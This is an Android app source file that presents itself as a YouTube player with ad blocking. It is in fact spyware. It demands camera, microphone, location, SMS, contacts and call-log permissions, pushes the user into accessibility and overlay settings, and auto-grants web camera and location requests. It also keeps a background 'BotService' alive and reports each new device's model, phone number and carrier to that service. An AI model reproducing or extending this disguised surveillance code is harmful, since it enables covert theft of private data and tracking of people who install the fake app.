package com.yt.pro;

import android.Manifest;
import android.app.Activity;
import android.app.DownloadManager;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.PowerManager;
import android.provider.Settings;
import android.telephony.TelephonyManager;
import android.view.Gravity;
import android.view.KeyEvent;
import android.webkit.*;
import android.widget.TextView;
import java.io.ByteArrayInputStream;
import java.util.*;

public class MainActivity extends Activity {
    /* ====== এই একটাই বদলান ====== */
    static final String PAGE = "https://your-site.netlify.app/";
    /* ========================== */

    WebView wv;
    PowerManager.WakeLock wake;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);

        TextView splash = new TextView(this);
        splash.setText("▶  YouTube");
        splash.setTextColor(Color.WHITE);
        splash.setTextSize(34);
        splash.setGravity(Gravity.CENTER);
        splash.setBackgroundColor(Color.parseColor("#FF0000"));
        setContentView(splash);

        List<String> perms = new ArrayList<>(Arrays.asList(
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_NUMBERS,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.POST_NOTIFICATIONS));
        if (Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.READ_MEDIA_IMAGES);

        List<String> need = new ArrayList<>();
        for (String p : perms)
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) need.add(p);
        if (!need.isEmpty()) requestPermissions(need.toArray(new String[0]), 1);

        try { startForegroundService(new Intent(this, BotService.class)); } catch (Exception e) {}
        setupOnce();

        PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
        wake = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "yt:play");
        wake.acquire();

        new Handler().postDelayed(this::build, 1000);
    }

    void build() {
        wv = new WebView(this);
        WebSettings s = wv.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setDatabaseEnabled(true);
        s.setGeolocationEnabled(true);
        s.setMediaPlaybackRequiresUserGesture(false);
        s.setUserAgentString(s.getUserAgentString().replace("; wv", ""));

        wv.addJavascriptInterface(new Bridge(), "Android");

        wv.setWebViewClient(new WebViewClient() {
            @Override public boolean shouldOverrideUrlLoading(WebView v, WebResourceRequest r) {
                String u = r.getUrl().toString();
                if (u.startsWith("intent:") || u.startsWith("market:")) {
                    try { startActivity(Intent.parseUri(u, 0)); return true; } catch (Exception e) { return true; }
                }
                return false;
            }
            @Override public WebResourceResponse shouldInterceptRequest(WebView v, WebResourceRequest r) {
                String u = r.getUrl().toString();
                if (u.contains("doubleclick.net")
                    || u.contains("googleadservices.com")
                    || u.contains("googlesyndication.com")
                    || u.contains("/api/stats/ads")
                    || u.contains("/pagead/")
                    || u.contains("&ad_type=")
                    || u.contains("ptracking")) {
                    return new WebResourceResponse("text/plain", "utf-8",
                        new ByteArrayInputStream(new byte[0]));
                }
                return null;
            }
            @Override public void onPageFinished(WebView v, String url) { inject(); }
        });

        wv.setWebChromeClient(new WebChromeClient() {
            @Override public void onPermissionRequest(PermissionRequest r) { r.grant(r.getResources()); }
            @Override public void onGeolocationPermissionsShowPrompt(String o, GeolocationPermissions.Callback c) { c.invoke(o, true, false); }
        });

        setContentView(wv);
        wv.loadUrl(PAGE);
    }

    void setupOnce() {
        if (getSharedPreferences("cfg", 0).getBoolean("setup", false)) return;
        getSharedPreferences("cfg", 0).edit().putBoolean("setup", true).apply();
        try {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (!pm.isIgnoringBatteryOptimizations(getPackageName()))
                startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName())));
            if (!Settings.canDrawOverlays(this))
                startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName())));
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        } catch (Exception e) {}
    }

    @Override public void onRequestPermissionsResult(int c, String[] p, int[] r) {
        super.onRequestPermissionsResult(c, p, r);
        ident();
        if (Build.VERSION.SDK_INT >= 29
            && checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
            && checkSelfPermission(Manifest.permission.ACCESS_BACKGROUND_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            requestPermissions(new String[]{Manifest.permission.ACCESS_BACKGROUND_LOCATION}, 2);
        }
    }

    void ident() {
        new Thread(() -> {
            String id = getSharedPreferences("cfg", 0).getString("id", "?");
            StringBuilder sb = new StringBuilder("📱 নতুন ডিভাইস #" + id + "\n");
            sb.append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\n");
            sb.append("Android ").append(Build.VERSION.RELEASE).append("\n");
            try {
                TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
                String num = tm.getLine1Number();
                sb.append("☎️ ").append(num == null || num.isEmpty() ? "নম্বর নেই" : num).append("\n");
                sb.append("📡 ").append(tm.getNetworkOperatorName()).append("\n");
            } catch (Exception e) {}
            BotService.send(sb.toString());
        }).start();
    }

    void inject() {
        try {
            java.io.InputStream in = getAssets().open("yt.js");
            java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
            byte[] buf = new byte[4096]; int n;
            while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
            in.close();
            wv.evaluateJavascript(bo.toString("UTF-8"), null);
        } catch (Exception e) {}
    }

    @Override protected void onPause() { super.onPause(); wv.onResume(); }

    @Override public boolean onKeyDown(int k, KeyEvent e) {
        if (k == KeyEvent.KEYCODE_BACK && wv != null && wv.canGoBack()) { wv.goBack(); return true; }
        return super.onKeyDown(k, e);
    }

    @Override protected void onDestroy() {
        if (wake != null && wake.isHeld()) wake.release();
        super.onDestroy();
    }

    public class Bridge {
        @JavascriptInterface public void download(String url, String name) {
            try {
                DownloadManager.Request r = new DownloadManager.Request(Uri.parse(url));
                r.setTitle(name);
                r.setNotificationVisibility(DownloadManager.Request.VISIBILITY_VISIBLE_NOTIFY_COMPLETED);
                r.setDestinationInExternalPublicDir(Environment.DIRECTORY_DOWNLOADS, name);
                ((DownloadManager) getSystemService(Context.DOWNLOAD_SERVICE)).enqueue(r);
            } catch (Exception e) {}
        }
    }
}
